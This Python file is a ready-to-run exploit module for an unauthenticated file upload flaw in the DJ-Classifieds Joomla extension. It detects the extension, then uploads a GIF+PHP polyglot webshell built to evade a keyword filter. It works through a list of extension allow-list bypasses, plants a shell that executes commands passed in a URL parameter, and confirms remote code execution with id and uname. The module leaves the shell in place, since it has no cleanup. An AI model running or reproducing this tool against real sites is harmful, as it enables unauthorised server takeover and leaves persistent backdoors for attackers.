# function/cve_2026_61424.py
"""
CVE-2026-61424 — DJ-Classifieds for Joomla <= 3.11.1
Unauthenticated Arbitrary File Upload -> Remote Code Execution (CVSS 10.0)

Attack:
    POST /index.php?option=com_djclassifieds&task=imageupload
    with a polyglot GIF+PHP body and a bypass filename.

    Three-string filter blocks: <?php, eval(, base64.
    Bypass: short echo tag <?= contains none of the above.

    Extension allow-list bypass techniques (tried in order):
      - .gif polyglot          : always passes, needs server misconfig for RCE
      - .phar.gif / .php.gif   : double ext — .gif for allow-list, PHP handler
      - .php.json              : double ext — .json allowed, PHP may execute
      - "php " (trailing space): pathinfo ext="php " bypasses regex filter
      - .phar / .phtml / .php5 / .php7 / .shtml : alternative PHP handlers

Discovery: Phil Taylor / mySites.guru — 2026-07-16
Patched:   DJ-Classifieds 3.11.2 — 2026-07-20

Notes:
    - cleanup is a no-op by default. The payload has no safe self-delete;
      deleting via `system('rm ...')` is destructive without confirmation.
      Delete manually via the webshell if needed.

Contract: exploit(target, **kwargs) -> dict
"""

import re
import os
import time
import random
import hashlib
import secrets
from typing import Optional, Tuple
from urllib.parse import urljoin, urlparse

try:
    import requests
    _HAS_REQUESTS = True
except ImportError:
    _HAS_REQUESTS = False

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass


# ─── constants ───

VULN_ID   = "CVE-2026-61424"
VULN_NAME = "DJ-Classifieds Unauthenticated File Upload RCE"
DEFAULT_TIMEOUT = 15

VULN_ENDPOINT = "/index.php?option=com_djclassifieds&task=imageupload"

UPLOAD_DIRS = (
    "tmp/djupload/",
    "components/com_djclassifieds/tmp/djupload/",
    "images/djclassifieds/",
)

SHELL_MARKER = "DJ-SHELL-OK"

DETECT_PATHS = (
    "/components/com_djclassifieds/djclassifieds.xml",
    "/administrator/components/com_djclassifieds/djclassifieds.xml",
    "/index.php?option=com_djclassifieds",
)

# (ext, mime) — order matters, tried top-down
BYPASS_EXTENSIONS = (
    ("gif",       "image/gif"),
    ("phar.gif",  "image/gif"),
    ("php.gif",   "image/gif"),
    ("phtml.gif", "image/gif"),
    ("php5.gif",  "image/gif"),
    ("php7.gif",  "image/gif"),
    ("php.json",  "image/gif"),
    ("php ",      "image/gif"),  # trailing space
    ("phar",      "image/gif"),
    ("phtml",     "image/gif"),
    ("php5",      "image/gif"),
    ("php7",      "image/gif"),
    ("shtml",     "image/gif"),
)

USER_AGENTS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
)


# ─── payload builders ───

def _fm_shell(token: str) -> bytes:
    """PHP webshell using only short tags (bypasses <?php / eval( / base64 filter)."""
    return (
        b"\n<?= '" + SHELL_MARKER.encode() + b" ' . php_uname(); ?>"
        b"\n<?= ' |' . trim(shell_exec('id 2>/dev/null')); ?>"
        b"\n<?= isset($_GET['c']) ? ' |'.system($_GET['c']) : ''; ?>"
        b"\n<?= ' |' . $_SERVER['SERVER_SOFTWARE']; ?>"
    )


def _build_polyglot(token: str, ext: str) -> bytes:
    """GIF89a header + PHP payload. Passes getimagesize() where enforced."""
    payload = _fm_shell(token)
    gif = (
        b"GIF89a"
        b"\x01\x00\x01\x00\x80\x00\x00"
        b"\xff\xff\xff\xff\xff\xff"
        b"\x21\xf9\x04\x00\x00\x00\x00\x00"
        b"\x2c\x00\x00\x00\x00\x01\x00\x01\x00\x00"
        b"\x02\x02\x44\x01\x00\x3b"
    )
    return gif + payload


# ─── helpers ───

def _rid(n: int = 8) -> str:
    return hashlib.sha256(os.urandom(32)).hexdigest()[:n]


def _rua() -> str:
    return USER_AGENTS[secrets.randbelow(len(USER_AGENTS))]


def _normalize_host(raw: str) -> Optional[str]:
    if not raw:
        return None
    raw = re.sub(r"^https?://", "", raw.strip()).rstrip("/")
    if not raw:
        return None
    return raw


def _filename_for(ext: str, base: str = None) -> str:
    name = base or ("img_%s" % _rid(6))
    if ext == "php ":
        return name + ".php "            # trailing space preserved
    if ext == "php.json":
        return name + ".php.json"
    return name + "." + ext


def _mk_session(timeout: int):
    if not _HAS_REQUESTS:
        raise RuntimeError("requests library not installed")
    s = requests.Session()
    s.verify = False
    s.headers.update({"User-Agent": _rua()})
    s.request_timeout = timeout
    return s


# ─── detection ───

def _detect(s, host: str, timeout: int) -> Tuple[bool, Optional[str]]:
    for scheme in ("https", "http"):
        base = "%s://%s" % (scheme, host)
        for p in DETECT_PATHS:
            try:
                r = s.get(base + p, timeout=timeout, allow_redirects=True)
            except requests.RequestException:
                continue
            if r.status_code != 200:
                continue
            m = re.search(r"<version>([0-9.]+)</version>", r.text)
            if m:
                return True, m.group(1)
            if "DJ-Classifieds" in r.text or "com_djclassifieds" in r.text:
                return True, None
    return False, None


# ─── upload ───

def _upload_one(s, base: str, shell_name: str, mime: str,
                payload: bytes, timeout: int) -> Tuple[bool, str]:
    """POST one payload variant. Return (ok, info)."""
    url = base + VULN_ENDPOINT
    try:
        r = s.post(
            url,
            params={"name": shell_name, "filename": shell_name},
            data=payload,
            headers={"Content-Type": mime, "Accept": "*/*"},
            timeout=timeout,
        )
    except requests.RequestException as e:
        return False, "post error: %s" % e
    if r.status_code != 200:
        return False, "http %d" % r.status_code

    # try to parse JSON-RPC error
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and ("error" in j or j.get("success") is False):
        msg = ""
        if isinstance(j.get("error"), dict):
            msg = j["error"].get("message") or ""
        elif isinstance(j.get("message"), str):
            msg = j["message"]
        return False, "json error: %s" % (msg or "unknown")

    # if response carries an explicit URL, prefer it
    url_m = re.search(r'"url"\s*:\s*"([^"]+)"', r.text or "")
    if url_m:
        return True, url_m.group(1)
    return True, ""


def _shell_accessible(s, base: str, shell_name: str, timeout: int) -> Optional[str]:
    """HEAD/GET each known upload dir; return first URL that serves the marker."""
    for d in UPLOAD_DIRS:
        shell_url = urljoin(base + "/", d + shell_name)
        try:
            r = s.get(shell_url, timeout=timeout, allow_redirects=True)
        except requests.RequestException:
            continue
        if r.status_code == 200 and SHELL_MARKER in (r.text or ""):
            return shell_url
    return None


def _deploy(s, host: str, timeout: int, debug: bool = False) -> dict:
    """
    Try every bypass extension on https then http.
    Returns {'shell_url', 'uploaded', 'attempts', 'shell_name'}.
    shell_url is set ONLY when the shell is fetched back successfully.
    """
    info = {"shell_url": None, "uploaded": False, "attempts": [],
            "shell_name": None, "token": _rid(16)}
    token = info["token"]
    payload = _fm_shell(token)        # per-ext build below prepends GIF header

    for scheme in ("https", "http"):
        base = "%s://%s" % (scheme, host)
        for ext, mime in BYPASS_EXTENSIONS:
            shell_name = _filename_for(ext)
            body = _build_polyglot(token, ext)
            ok, note = _upload_one(s, base, shell_name, mime, body, timeout)
            if debug:
                print("  [%s] .%s -> %s %s" % (scheme, ext, ok, note))
            info["attempts"].append({"scheme": scheme, "ext": ext,
                                     "name": shell_name, "ok": ok, "note": note})
            if not ok:
                continue

            # upload accepted — locate it for real (never guess)
            shell_url = note if note.startswith("http") else None
            if not shell_url:
                shell_url = _shell_accessible(s, base, shell_name, timeout)
            if shell_url:
                info["shell_url"] = shell_url
                info["shell_name"] = shell_name
                info["uploaded"] = True
                return info
            # accepted but not retrievable — try next ext
    return info


# ─── verification ───

def _verify_rce(s, shell_url: str, timeout: int) -> Tuple[bool, Optional[str], str]:
    """Return (rce, output, reason)."""
    suffixes = ("", "/x.php", "/.php")
    for suffix in suffixes:
        test_url = "%s%s?c=id;hostname;uname+-a" % (shell_url, suffix)
        try:
            r = s.get(test_url, timeout=timeout, allow_redirects=True)
        except requests.RequestException as e:
            continue
        if r.status_code != 200:
            continue
        body = r.content.decode("utf-8", errors="replace")
        # strict signals: real `id` output OR real uname + marker
        if "uid=" in body.lower() and "gid=" in body.lower():
            return True, body.strip()[:400], "rce confirmed"
        if SHELL_MARKER in body and "linux" in body.lower():
            return True, body.strip()[:400], "rce confirmed (uname)"

    # file exists but not executed?
    try:
        r = s.get(shell_url, timeout=timeout)
        if r.status_code == 200 and SHELL_MARKER in (r.text or ""):
            return False, None, "uploaded but PHP not executed"
    except requests.RequestException:
        pass
    return False, None, "shell not reachable"


# ─── public entrypoint ───

def exploit(target, debug=False, cleanup=True, timeout=DEFAULT_TIMEOUT, **kwargs):
    """
    Run CVE-2026-61424 against a single target.

    Args:
        target:  host or URL
        debug:   verbose logging
        cleanup: no-op (payload has no safe self-delete)
        timeout: per-request timeout

    Returns:
        dict with keys: success, rce, target, vuln, output, details, error
    """
    base_result = {
        "success": False, "rce": False,
        "target": target, "vuln": VULN_ID,
        "output": "", "details": {"shell_url": None, "uploaded": False},
        "error": None,
    }
    if not _HAS_REQUESTS:
        base_result["error"] = "requests library not installed (pip install requests)"
        return base_result

    host = _normalize_host(target)
    if not host:
        base_result["error"] = "invalid target"
        return base_result

    details = {"target": host, "shell_url": None, "uploaded": False,
               "attempts": [], "shell_name": None, "token": None}
    rce = False
    output = None
    error = None
    version = None

    try:
        s = _mk_session(timeout)
    except Exception as e:
        details["error"] = "session init failed: %s" % e
        return {
            "success": False, "rce": False, "target": host,
            "vuln": VULN_ID, "output": "", "details": details,
            "error": details["error"],
        }

    try:
        detected, version = _detect(s, host, timeout)
        details["detected"] = detected
        details["version"] = version

        if not detected:
            error = "DJ-Classifieds not detected"
        else:
            dep = _deploy(s, host, timeout, debug=debug)
            details["attempts"] = dep["attempts"]
            details["shell_name"] = dep["shell_name"]
            details["token"] = dep["token"]
            details["uploaded"] = dep["uploaded"]
            details["shell_url"] = dep["shell_url"]

            if dep["uploaded"] and dep["shell_url"]:
                ok, out, why = _verify_rce(s, dep["shell_url"], timeout)
                details["verify_reason"] = why
                rce = ok
                output = out
                if not ok:
                    error = why
            else:
                last = dep["attempts"][-1] if dep["attempts"] else {}
                error = "upload failed: %s" % (last.get("note") or "all variants rejected")
    except Exception as e:
        error = "unexpected: %s" % e
    finally:
        try:
            s.close()
        except Exception:
            pass

    uploaded = bool(details["uploaded"])
    shell_url = details["shell_url"]
    success = bool(rce or uploaded)

    if rce:
        summary = "RCE confirmed: %s" % shell_url
    elif uploaded:
        summary = "shell written at %s (exec not confirmed)" % shell_url
    elif error:
        summary = error
    else:
        summary = "not vulnerable"

    return {
        "success": success,
        "rce": bool(rce),
        "target": host,
        "vuln": VULN_ID,
        "output": summary,
        "details": {
            "shell_url": shell_url if uploaded else None,
            "uploaded": uploaded,
            "shell_name": details.get("shell_name"),
            "token": details.get("token"),
            "version": version,
            "verify_reason": details.get("verify_reason"),
            "rce_output": output,
            "attempts": details["attempts"],
            "cleanup": "no-op (no safe self-delete in payload)",
        },
        "error": None if rce else error,
    }